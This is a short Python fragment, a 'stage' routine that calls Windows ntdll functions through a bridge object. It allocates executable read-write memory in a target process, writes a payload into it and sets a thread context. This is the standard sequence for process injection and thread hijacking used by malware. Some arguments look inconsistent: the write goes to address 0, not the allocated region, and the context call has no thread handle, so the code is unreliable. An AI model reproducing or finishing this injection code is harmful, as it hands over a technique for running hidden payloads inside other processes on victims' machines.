def stage(bridge, process, payload, context):
 bridge.invoke("ntdll", "NtAllocateVirtualMemory", process, 0, 0, 4096, 0x3000, 0x40)
 bridge.invoke("ntdll", "NtWriteVirtualMemory", process, 0, payload, 0, 0)
 bridge.invoke("ntdll", "NtSetContextThread", context, 0)
